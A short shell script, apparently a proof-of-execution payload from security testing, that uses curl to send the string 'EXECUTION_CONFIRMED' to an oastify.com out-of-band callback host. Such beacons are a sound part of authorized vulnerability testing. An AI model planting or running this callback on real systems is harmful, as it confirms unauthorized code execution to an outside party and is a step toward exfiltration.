#!/bin/sh

RESULT=$(printf 'EXECUTION_CONFIRMED')

curl -sS --max-time 10 \
"https://g6n2ptlhoqu15dsd7cala5i4evkm8gw5.oastify.com/exec-002?result=$RESULT"
